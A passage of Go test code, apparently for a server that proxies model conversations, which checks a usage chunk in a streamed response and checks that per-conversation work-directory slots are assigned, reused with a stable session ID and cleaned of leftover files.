	if ch, _ := last["choices"].([]any); last["usage"] == nil || ch == nil || len(ch) != 0 {
		t.Errorf("usage chunk wrong: %v\n%s", last, raw)
	}
}

// Work-dir slots: a conversation gets its preferred slot when free, the next
// free one otherwise, and a reused slot dir is always freshly created, with
// the slot's fixed session ID (stable paths keep the prompt cache).
func TestRoundDirSlots(t *testing.T) {
	s := New(Config{WorkRoot: t.TempDir(), Concurrency: 2})
	a, b := s.takeSlot("1aaaaaaaaaaaaaaa"), s.takeSlot("1aaaaaaaaaaaaaaa")
	if a != 1 || b != 0 || s.takeSlot("0") != -1 {
		t.Fatalf("slots %d %d", a, b)
	}
	s.releaseSlot(b)

	dir, session, err := s.roundDir(t.Context(), a)
	if err != nil || filepath.Base(dir) != "artex-round-slot1" || session != s.sessions[1] || len(session) != 36 {
		t.Fatalf("dir %q session %q err %v", dir, session, err)
	}
	if err := os.WriteFile(filepath.Join(dir, "leftover"), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	// Even if cleanup was skipped, the next round in the slot starts empty.
	dir2, session2, err := s.roundDir(t.Context(), a)
	if err != nil || dir2 != dir || session2 != session {
		t.Fatalf("reuse: dir %q session %q err %v", dir2, session2, err)
	}
	if _, err := os.Stat(filepath.Join(dir, "leftover")); !os.IsNotExist(err) {
		t.Fatalf("leftover survived: %v", err)
	}
	if dir3, session3, err := s.roundDir(t.Context(), -1); err != nil || session3 != "" || dir3 == dir {
		t.Fatalf("no slot: dir %q session %q err %v", dir3, session3, err)
	}
}
